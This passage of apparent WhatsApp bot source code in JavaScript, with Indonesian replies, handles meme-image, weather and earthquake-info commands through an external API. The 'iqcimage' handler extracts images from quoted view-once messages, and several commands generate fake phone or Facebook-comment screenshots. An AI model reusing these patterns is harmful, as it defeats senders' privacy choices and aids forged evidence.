        if (partsMaju.length < 2) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ ᴀᴛᴀᴜ ᴋᴜʀᴀɴɢ ʟᴇɴɢᴋᴀᴘ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴍᴀᴊᴜʟᴜ ᴛᴇᴋꜱ ꜱᴀᴛᴜ | ᴛᴇᴋꜱ ᴅᴜᴀ`', msg)
        try {
          const apiUrlMaju = `https://api.cuki.biz.id/api/canvas/meme/majulu?apikey=${cukiApiKey}&text1=${encodeURIComponent(partsMaju[0])}&text2=${encodeURIComponent(partsMaju[1])}`
          await sendImage(sock, jid, apiUrlMaju, `> 乂 *ᴍᴀᴊᴜʟᴜ — ᴍᴇᴍᴇ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ PELAJARAN ] -----------------------\\

      case 'pelajaran': {
        const partsPelajaran = text.split('|').map(s => s.trim())
        if (partsPelajaran.length < 2) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ ᴀᴛᴀᴜ ᴋᴜʀᴀɴɢ ʟᴇɴɢᴋᴀᴘ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴘᴇʟᴀᴊᴀʀᴀɴ ᴛᴇᴋꜱ ꜱᴀᴛᴜ | ᴛᴇᴋꜱ ᴅᴜᴀ`', msg)
        try {
          const apiUrlPelajaran = `https://api.cuki.biz.id/api/canvas/meme/pelajaran?apikey=${cukiApiKey}&text1=${encodeURIComponent(partsPelajaran[0])}&text2=${encodeURIComponent(partsPelajaran[1])}`
          await sendImage(sock, jid, apiUrlPelajaran, `> 乂 *ᴘᴇʟᴀᴊᴀʀᴀɴ — ᴍᴇᴍᴇ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ PILIHAN ] -----------------------\\

      case 'pilihan': {
        const partsPilihan = text.split('|').map(s => s.trim())
        if (partsPilihan.length < 3) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ ᴀᴛᴀᴜ ᴋᴜʀᴀɴɢ ʟᴇɴɢᴋᴀᴘ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴘɪʟɪʜᴀɴ ᴛᴇᴋꜱ ꜱᴀᴛᴜ | ᴛᴇᴋꜱ ᴅᴜᴀ | ᴛᴇᴋꜱ ᴛɪɢᴀ`', msg)
        try {
          const apiUrlPilihan = `https://api.cuki.biz.id/api/canvas/meme/pilihan?apikey=${cukiApiKey}&text1=${encodeURIComponent(partsPilihan[0])}&text2=${encodeURIComponent(partsPilihan[1])}&text3=${encodeURIComponent(partsPilihan[2])}`
          await sendImage(sock, jid, apiUrlPilihan, `> 乂 *ᴘɪʟɪʜᴀɴ — ᴍᴇᴍᴇ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ SQUIDWINDOW ] -----------------------\\

      case 'squidwindow': {
        const partsSquid = text.split('|').map(s => s.trim())
        if (partsSquid.length < 2) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ ᴀᴛᴀᴜ ᴋᴜʀᴀɴɢ ʟᴇɴɢᴋᴀᴘ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ꜱQᴜɪᴅᴡɪɴᴅᴏᴡ ᴛᴇᴋꜱ ꜱᴀᴛᴜ | ᴛᴇᴋꜱ ᴅᴜᴀ`', msg)
        try {
          const apiUrlSquid = `https://api.cuki.biz.id/api/canvas/meme/squidwindow?apikey=${cukiApiKey}&text1=${encodeURIComponent(partsSquid[0])}&text2=${encodeURIComponent(partsSquid[1])}`
          await sendImage(sock, jid, apiUrlSquid, `> 乂 *ꜱǫᴜɪᴅ ᴡɪɴᴅᴏᴡ — ᴍᴇᴍᴇ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ TWOBUTTONS ] -----------------------\\

      case 'twobuttons': {
        const partsTwoBtn = text.split('|').map(s => s.trim())
        if (partsTwoBtn.length < 2) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ ᴀᴛᴀᴜ ᴋᴜʀᴀɴɢ ʟᴇɴɢᴋᴀᴘ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴛᴡᴏʙᴜᴛᴛᴏɴꜱ ᴛᴇᴋꜱ ꜱᴀᴛᴜ | ᴛᴇᴋꜱ ᴅᴜᴀ`', msg)
        try {
          const apiUrlTwoBtn = `https://api.cuki.biz.id/api/canvas/meme/twobuttons?apikey=${cukiApiKey}&text1=${encodeURIComponent(partsTwoBtn[0])}&text2=${encodeURIComponent(partsTwoBtn[1])}`
          await sendImage(sock, jid, apiUrlTwoBtn, `> 乂 *ᴛᴡᴏ ʙᴜᴛᴛᴏɴꜱ — ᴍᴇᴍᴇ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

//---------------------[ IQCIMAGE / IQC-IMAGE ] -----------------------\\

case 'iqcimage':
case 'iqc-image': {
  const elynnBaileysModule = await import('elynn-baileys')
  const downloadContentFromMessage = elynnBaileysModule.downloadContentFromMessage
  const formDataModule = await import('form-data')
  const FormDataIQCImg = formDataModule.default || formDataModule
  const axiosModule = await import('axios')
  const axiosIQCImg = axiosModule.default || axiosModule

  let quotedIQCImg = null
  if (msg.message && msg.message.extendedTextMessage && msg.message.extendedTextMessage.contextInfo && msg.message.extendedTextMessage.contextInfo.quotedMessage) {
    quotedIQCImg = msg.message.extendedTextMessage.contextInfo.quotedMessage
  } else if (msg.message && msg.message.imageMessage && msg.message.imageMessage.contextInfo && msg.message.imageMessage.contextInfo.quotedMessage) {
    quotedIQCImg = msg.message.imageMessage.contextInfo.quotedMessage
  }

  let selfImgIQC = null
  if (msg.message && msg.message.imageMessage) {
    selfImgIQC = msg.message.imageMessage
  } else if (msg.message && msg.message.documentMessage && msg.message.documentMessage.mimetype && msg.message.documentMessage.mimetype.includes('image')) {
    selfImgIQC = msg.message.documentMessage
  }

  let imageUrlIQCImg = ''
  let textIQCImg = ''
  let batteryIQCImg = ''
  let timeIQCImg = ''
  let providerIQCImg = ''
  let imageBufferIQCImg = null
  let messageToDownloadIQCImg = null

  if (selfImgIQC) {
    messageToDownloadIQCImg = selfImgIQC
  } else if (quotedIQCImg) {
    if (quotedIQCImg.imageMessage) {
      messageToDownloadIQCImg = quotedIQCImg.imageMessage
    } else if (quotedIQCImg.documentMessage && quotedIQCImg.documentMessage.mimetype && quotedIQCImg.documentMessage.mimetype.includes('image')) {
      messageToDownloadIQCImg = quotedIQCImg.documentMessage
    } else if (quotedIQCImg.viewOnceMessage && quotedIQCImg.viewOnceMessage.message && quotedIQCImg.viewOnceMessage.message.imageMessage) {
      messageToDownloadIQCImg = quotedIQCImg.viewOnceMessage.message.imageMessage
    } else if (quotedIQCImg.viewOnceMessageV2 && quotedIQCImg.viewOnceMessageV2.message && quotedIQCImg.viewOnceMessageV2.message.imageMessage) {
      messageToDownloadIQCImg = quotedIQCImg.viewOnceMessageV2.message.imageMessage
    } else if (quotedIQCImg.viewOnceMessageV2Extension && quotedIQCImg.viewOnceMessageV2Extension.message && quotedIQCImg.viewOnceMessageV2Extension.message.imageMessage) {
      messageToDownloadIQCImg = quotedIQCImg.viewOnceMessageV2Extension.message.imageMessage
    }
  }

  if (messageToDownloadIQCImg) {
    try {
      const streamIQCImg = await downloadContentFromMessage(messageToDownloadIQCImg, 'image')
      let bufferArrayIQCImg = []
      for await (const chunk of streamIQCImg) {
        bufferArrayIQCImg.push(chunk)
      }
      imageBufferIQCImg = Buffer.concat(bufferArrayIQCImg)
    } catch (downloadError) {
      return reply(sock, jid, '> ⬣ ɢᴀɢᴀʟ ᴍᴇɴɢᴜɴᴅᴜʜ ᴍᴇᴅɪᴀ ᴅᴀʀɪ ᴡʜᴀᴛꜱᴀᴘᴘ. ᴘᴀꜱᴛɪᴋᴀɴ ɢᴀᴍʙᴀʀ ᴛɪᴅᴀᴋ ᴋᴀᴅᴀʟᴜᴡᴀʀꜱᴀ ᴀᴛᴀᴜ ʀᴜꜱᴀᴋ.', msg)
    }
  }

  if (imageBufferIQCImg) {
    try {
      const formUploadImgBBIQCImg = new FormDataIQCImg()
      const base64ImageStringIQCImg = imageBufferIQCImg.toString('base64')
      formUploadImgBBIQCImg.append('image', base64ImageStringIQCImg)

      const imgBBApiKeyString = String(config.imgBB?.apiKey || '')
      const imgBBUploadEndpointUrl = `https://api.imgbb.com/1/upload?key=${imgBBApiKeyString}`

      const requestHeadersImgBB = formUploadImgBBIQCImg.getHeaders()

      const uploadResponseImgBBIQCImg = await axiosIQCImg.post(imgBBUploadEndpointUrl, formUploadImgBBIQCImg, {
        headers: requestHeadersImgBB,
        timeout: 30000
      })

      if (uploadResponseImgBBIQCImg.data && uploadResponseImgBBIQCImg.data.success && uploadResponseImgBBIQCImg.data.data && uploadResponseImgBBIQCImg.data.data.url) {
        imageUrlIQCImg = uploadResponseImgBBIQCImg.data.data.url
      } else {
        return reply(sock, jid, '> ⬣ ɢᴀɢᴀʟ ᴍᴇɴɢᴜɴɢɢᴀʜ ɢᴀᴍʙᴀʀ ᴋᴇ ꜱᴇʀᴠᴇʀ ɪᴍɢʙʙ. ʀᴇꜱᴘᴏɴꜱ ᴀᴘɪ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ ᴀᴛᴀᴜ ɢᴀɢᴀʟ ᴅɪᴘʀᴏꜱᴇꜱ.', msg)
      }
    } catch (uploadErrorImgBB) {
      return reply(sock, jid, '> ⬣ ᴛᴇʀᴊᴀᴅɪ ᴋᴇꜱᴀʟᴀʜᴀɴ ᴋᴏɴᴇᴋꜱɪ ꜱᴀᴀᴛ ᴍᴇɴɢᴜɴɢɢᴀʜ ɢᴀᴍʙᴀʀ ᴋᴇ ꜱᴇʀᴠᴇʀ ɪᴍɢʙʙ. ᴘᴀꜱᴛɪᴋᴀɴ ᴀᴘɪ ᴋᴇʏ ᴠᴀʟɪᴅ ᴅᴀɴ ᴛɪᴅᴀᴋ ʟɪᴍɪᴛ.', msg)
    }

    const partsIQCImg = text ? text.split('|').map(stringPiece => stringPiece.trim()) : []
    textIQCImg = partsIQCImg[0] && partsIQCImg[0] !== '' ? partsIQCImg[0] : 'Image'
    batteryIQCImg = partsIQCImg[1] && partsIQCImg[1] !== '' ? partsIQCImg[1] : ''
    timeIQCImg = partsIQCImg[2] && partsIQCImg[2] !== '' ? partsIQCImg[2] : ''
    providerIQCImg = partsIQCImg[3] && partsIQCImg[3] !== '' ? partsIQCImg[3] : ''

  } else {
    const partsIQCImg = text ? text.split('|').map(stringPiece => stringPiece.trim()) : []
    textIQCImg = partsIQCImg[0] && partsIQCImg[0] !== '' ? partsIQCImg[0] : ''
    batteryIQCImg = partsIQCImg[1] && partsIQCImg[1] !== '' ? partsIQCImg[1] : ''
    timeIQCImg = partsIQCImg[2] && partsIQCImg[2] !== '' ? partsIQCImg[2] : ''
    providerIQCImg = partsIQCImg[3] && partsIQCImg[3] !== '' ? partsIQCImg[3] : ''
    imageUrlIQCImg = partsIQCImg[4] && partsIQCImg[4] !== '' ? partsIQCImg[4] : ''
  }

  if (!textIQCImg || !imageUrlIQCImg) {
    const errorMessageWrongFormat = '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴅᴇɴɢᴀɴ ʀᴇᴘʟʏ ꜰᴏᴛᴏ : `.ɪQᴄɪᴍᴀɢᴇ ᴛᴇᴋꜱ | ʙᴀᴛᴇʀᴀɪ | 12.00 | ᴛᴇʟᴋᴏᴍꜱᴇʟ`\n> ⬡ ᴀᴛᴀᴜ ᴀᴄᴀᴋ ᴅᴇɴɢᴀɴ ʀᴇᴘʟʏ ꜰᴏᴛᴏ : `.ɪQᴄɪᴍᴀɢᴇ ᴛᴇᴋꜱ`\n> ⬡ ᴅᴇɴɢᴀɴ ᴜʀʟ : `.ɪQᴄɪᴍᴀɢᴇ ᴛᴇᴋꜱ | ʙᴀᴛᴇʀᴀɪ | 12.00 | ᴛᴇʟᴋᴏᴍꜱᴇʟ | ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`'
    return reply(sock, jid, errorMessageWrongFormat, msg)
  }

  if (!batteryIQCImg || !timeIQCImg || !providerIQCImg) {
    const providersListIQCImg = ['INDOSAT', 'XL', 'TELKOMSEL', 'SMARTFREN', 'TRI', 'AXIS', 'LIVE.ON', 'BY.U']
    const randomBatteryValue = Math.floor(Math.random() * 100) + 1
    batteryIQCImg = String(randomBatteryValue)

    const randomHourValue = String(Math.floor(Math.random() * 24)).padStart(2, '0')
    const randomMinuteValue = String(Math.floor(Math.random() * 60)).padStart(2, '0')
    timeIQCImg = `${randomHourValue}.${randomMinuteValue}`

    const randomProviderIndex = Math.floor(Math.random() * providersListIQCImg.length)
    providerIQCImg = providersListIQCImg[randomProviderIndex]
  }

  try {
    const encodedImageUrl = encodeURIComponent(imageUrlIQCImg)
    const encodedText = encodeURIComponent(textIQCImg)
    const encodedBattery = encodeURIComponent(batteryIQCImg)
    const encodedTime = encodeURIComponent(timeIQCImg)
    const encodedProvider = encodeURIComponent(providerIQCImg.toUpperCase())

    const apiUrlIQCImg = `https://api.cuki.biz.id/api/maker/iqc-image?apikey=${cukiApiKey}&image=${encodedImageUrl}&text=${encodedText}&battery=${encodedBattery}&time=${encodedTime}&provider=${encodedProvider}`

    const captionStringIQCImg = `> 乂 *ɪǫᴄ ɪᴍᴀɢᴇ\n> ʙᴀᴛᴇʀᴀɪ : \`${batteryIQCImg}%\`\n> ᴡᴀᴋᴛᴜ : \`${timeIQCImg}\`\n> ᴘʀᴏᴠɪᴅᴇʀ : \`${providerIQCImg.toUpperCase()}\``

    await sendImage(sock, jid, apiUrlIQCImg, captionStringIQCImg, msg)
  } catch (apiExecutionError) {
    logError(cmd, apiExecutionError, pushname, sender, jid, body)
    const _errTxt = `> ❌ @${sender.split('@')[0]} ɢᴀɢᴀʟ ɢᴇɴᴇʀᴀᴛᴇ ɪǫᴄ ɪᴍᴀɢᴇ\n> ⬡ ${apiExecutionError?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
    await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
  }

  await reactDone()
  break
}

      //---------------------[ ROASTING ] -----------------------\\

      case 'roasting': {
        const partsRoasting = text.split('|').map(s => s.trim())
        if (partsRoasting.length < 3) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ ᴀᴛᴀᴜ ᴋᴜʀᴀɴɢ ʟᴇɴɢᴋᴀᴘ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ʀᴏᴀꜱᴛɪɴɢ ᴛᴇᴋꜱ ꜱᴀᴛᴜ | ᴛᴇᴋꜱ ᴅᴜᴀ | ᴛᴇᴋꜱ ᴛɪɢᴀ`', msg)
        try {
          const apiUrlRoasting = `https://api.cuki.biz.id/api/maker/roasting?apikey=${cukiApiKey}&teks1=${encodeURIComponent(partsRoasting[0])}&teks2=${encodeURIComponent(partsRoasting[1])}&teks3=${encodeURIComponent(partsRoasting[2])}`
          await sendImage(sock, jid, apiUrlRoasting, `> 乂 *ʀᴏᴀꜱᴛɪɴɢ — ᴍᴀᴋᴇʀ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ THEJANSEN ] -----------------------\\

      case 'thejansen': {
        const { url: imageUrlJansen } = await getImageUrlFromMsg(msg, text)
        if (!imageUrlJansen) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴋɪʀɪᴍ/ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ : `.ᴛʜᴇᴊᴀɴꜱᴇɴ`\n> ⬡ ᴀᴛᴀᴜ ɢᴜɴᴀᴋᴀɴ ᴜʀʟ : `.ᴛʜᴇᴊᴀɴꜱᴇɴ ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const apiUrlJansen = `https://api.cuki.biz.id/api/maker/thejansen?apikey=${cukiApiKey}&image=${encodeURIComponent(imageUrlJansen)}`
          await sendImage(sock, jid, apiUrlJansen, `> 乂 *ᴛʜᴇ ᴊᴀɴꜱᴇɴ — ᴍᴀᴋᴇʀ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ FBCOMMENT / FBCOMMAND ] -----------------------\\

      case 'fbcomment':
      case 'fbcommand': {
        const { url: ppUrlFB, fromUpload: fbFromUpload } = await getImageUrlFromMsg(msg, text)
        let nameFB = '', commentFB = ''
        if (fbFromUpload) {
          const parts = text.split('|').map(s => s.trim())
          nameFB = parts[0] || 'User'
          commentFB = parts[1] || 'Komentar'
        } else {
          const parts = text.split('|').map(s => s.trim())
          nameFB = parts[0]
          commentFB = parts[1]
        }
        if (!nameFB || !commentFB || !ppUrlFB) return reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ.\n> ⬡ ᴋɪʀɪᴍ/ʀᴇᴘʟʏ ꜰᴏᴛᴏ ᴅᴇɴɢᴀɴ ᴄᴀᴘᴛɪᴏɴ : `.ꜰʙᴄᴏᴍᴍᴇɴᴛ ɴᴀᴍᴀ | ᴋᴏᴍᴇɴᴛᴀʀ`\n> ⬡ ᴅᴇɴɢᴀɴ ᴜʀʟ : `.ꜰʙᴄᴏᴍᴍᴇɴᴛ ɴᴀᴍᴀ | ᴋᴏᴍᴇɴᴛᴀʀ | ʜᴛᴛᴘꜱ://ʟɪɴᴋ.ᴄᴏᴍ/ꜰᴏᴛᴏ.ᴊᴘɢ`', msg)
        try {
          const apiUrl = `https://api.cuki.biz.id/api/canvas/fbcommand?apikey=${cukiApiKey}&name=${encodeURIComponent(nameFB)}&comment=${encodeURIComponent(commentFB)}&ppurl=${encodeURIComponent(ppUrlFB)}`
          await sendImage(sock, jid, apiUrl, `> 乂 *ꜰʙ ᴄᴏᴍᴍᴇɴᴛ — ᴄᴀɴᴠᴀꜱ*`, msg)
        } catch (err) {
          logError(cmd, err, pushname, sender, jid, body)
          const _errTxt = `> ❌ @${sender.split('@')[0]} ᴇʀʀᴏʀ ꜱᴀᴀᴛ ᴍᴇɴᴊᴀʟᴀɴᴋᴀɴ ᴘᴇʀɪɴᴛᴀʜ \`.${cmd}\`\n> ⬡ ᴘᴇꜱᴀɴ: ${err?.message || 'ᴜɴᴋɴᴏᴡɴ ᴇʀʀᴏʀ'}\n> ⬡ ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`
          await sock.sendMessage(jid, { text: _errTxt, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ BMKG / INFOGEMPA / GEMPA ] -----------------------\\

      case 'bmkg':
      case 'infogempa':
      case 'gempa': {
        try {
          const responApiInfoGempa = await axios.get(`https://api.cuki.biz.id/api/info/bmkg?apikey=${cukiApiKey}`)
          if (responApiInfoGempa.data && responApiInfoGempa.data.statusCode === 200 && responApiInfoGempa.data.status) {
            const dataGempaOtomatisBmkg = responApiInfoGempa.data.data.auto.Infogempa.gempa
            let teksInformasiGempaTerkini = `> 乂 *ɪɴꜰᴏ ɢᴇᴍᴘᴀ\n\n`
            teksInformasiGempaTerkini += `╭─[ ✦ *ᴅᴀᴛᴀ ɢᴇᴍᴘᴀ ᴛᴇʀʙᴀʀᴜ* ]\n`
            teksInformasiGempaTerkini += `│ ⬡ ᴛᴀɴɢɢᴀʟ : \`${dataGempaOtomatisBmkg.Tanggal}\`\n`
            teksInformasiGempaTerkini += `│ ⬡ ᴊᴀᴍ : \`${dataGempaOtomatisBmkg.Jam}\`\n`
            teksInformasiGempaTerkini += `│ ⬡ ᴍᴀɢɴɪᴛᴜᴅᴏ : \`${dataGempaOtomatisBmkg.Magnitude} ꜱʀ\`\n`
            teksInformasiGempaTerkini += `│ ⬡ ᴋᴇᴅᴀʟᴀᴍᴀɴ : \`${dataGempaOtomatisBmkg.Kedalaman}\`\n`
            teksInformasiGempaTerkini += `│ ⬡ ᴋᴏᴏʀᴅɪɴᴀᴛ : \`${dataGempaOtomatisBmkg.Lintang}, ${dataGempaOtomatisBmkg.Bujur}\`\n`
            teksInformasiGempaTerkini += `│ ⬡ ᴡɪʟᴀʏᴀʜ : \`${dataGempaOtomatisBmkg.Wilayah}\`\n`
            teksInformasiGempaTerkini += `│ ⬡ ᴘᴏᴛᴇɴꜱɪ : \`${dataGempaOtomatisBmkg.Potensi}\`\n`
            teksInformasiGempaTerkini += `│ ⬡ ᴅɪʀᴀꜱᴀᴋᴀɴ : \`${dataGempaOtomatisBmkg.Dirasakan}\`\n`
            teksInformasiGempaTerkini += `╰─⬣\n\n`
            teksInformasiGempaTerkini += `> ⬡ ꜱᴇʟᴀʟᴜ ᴡᴀꜱᴘᴀᴅᴀ ᴅᴀɴ ᴘᴀɴᴛᴀᴜ ɪɴꜰᴏʀᴍᴀꜱɪ ʀᴇꜱᴍɪ ᴅᴀʀɪ ʙᴍᴋɢ ꜱᴇᴛᴇᴍᴘᴀᴛ.`
            const tautanPetaGuncanganBmkg = dataGempaOtomatisBmkg.downloadShakemap
            await sock.sendMessage(jid, {
              image: { url: tautanPetaGuncanganBmkg },
              caption: teksInformasiGempaTerkini.trim(),
              contextInfo: {
                isForwarded: true,
                forwardingScore: 9999999,
                forwardedNewsletterMessageInfo: {
                  newsletterJid: config.channelId,
                  newsletterName: config.channelName,
                  serverMessageId: 143
                }
              }
            }, { quoted: msg })
          } else {
            await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
          }
        } catch (errorPencarianBmkg) {
          console.error(errorPencarianBmkg)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ CUACA / INFOCUACA ] -----------------------\\

      case 'cuaca':
      case 'infocuaca': {
        if (!text) return reply(sock, jid, '> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɴᴀᴍᴀ ᴋᴏᴛᴀ ᴀᴛᴀᴜ ᴡɪʟᴀʏᴀʜ ʏᴀɴɢ ɪɴɢɪɴ ᴅɪᴄᴇᴋ ᴄᴜᴀᴄᴀɴʏᴀ.\n> ⬡ ᴄᴏɴᴛᴏʜ : `.ᴄᴜᴀᴄᴀ ᴍᴀʟᴀɴɢ`', msg)
        try {
          const lokasiPencarianCuaca = encodeURIComponent(text.trim())
          const responApiInfoCuaca = await axios.get(`https://api.cuki.biz.id/api/info/cuaca?apikey=${cukiApiKey}&q=${lokasiPencarianCuaca}`)
          if (responApiInfoCuaca.data && responApiInfoCuaca.data.statusCode === 200 && responApiInfoCuaca.data.status) {
            const dataInformasiCuacaLengkap = responApiInfoCuaca.data.data
            let teksInformasiCuacaDaerah = `> 乂 *ɪɴꜰᴏ ᴄᴜᴀᴄᴀ\n\n`
            teksInformasiCuacaDaerah += `╭─[ ✦ *ʟᴏᴋᴀꜱɪ ᴅᴀɴ ᴋᴏɴᴅɪꜱɪ* ]\n`
            teksInformasiCuacaDaerah += `│ ⬡ ᴛᴇᴍᴘᴀᴛ : \`${dataInformasiCuacaLengkap.place}, ${dataInformasiCuacaLengkap.country}\`\n`
            teksInformasiCuacaDaerah += `│ ⬡ ᴄᴜᴀᴄᴀ : \`${dataInformasiCuacaLengkap.weather}\`\n`
            teksInformasiCuacaDaerah += `│ ⬡ ꜱᴜʜᴜ ꜱᴀᴀᴛ ɪɴɪ : \`${dataInformasiCuacaLengkap.temperature_c}°C\`\n`
            teksInformasiCuacaDaerah += `│ ⬡ ꜱᴜʜᴜ ᴍɪɴɪᴍᴜᴍ : \`${dataInformasiCuacaLengkap.min_temperature_c}°C\`\n`
            teksInformasiCuacaDaerah += `│ ⬡ ꜱᴜʜᴜ ᴍᴀᴋꜱɪᴍᴜᴍ : \`${dataInformasiCuacaLengkap.max_temperature_c}°C\`\n`
            teksInformasiCuacaDaerah += `│ ⬡ ᴋᴇʟᴇᴍʙᴀᴘᴀɴ : \`${dataInformasiCuacaLengkap.humidity_percent}%\`\n`
            teksInformasiCuacaDaerah += `│ ⬡ ᴋᴇᴄᴇᴘᴀᴛᴀɴ ᴀɴɢɪɴ : \`${dataInformasiCuacaLengkap.wind_kmh} ᴋᴍ/ᴊᴀᴍ\`\n`
            teksInformasiCuacaDaerah += `│ ⬡ ᴋᴏᴏʀᴅɪɴᴀᴛ : \`${dataInformasiCuacaLengkap.coord.lat}, ${dataInformasiCuacaLengkap.coord.lon}\`\n`
            teksInformasiCuacaDaerah += `╰─⬣`
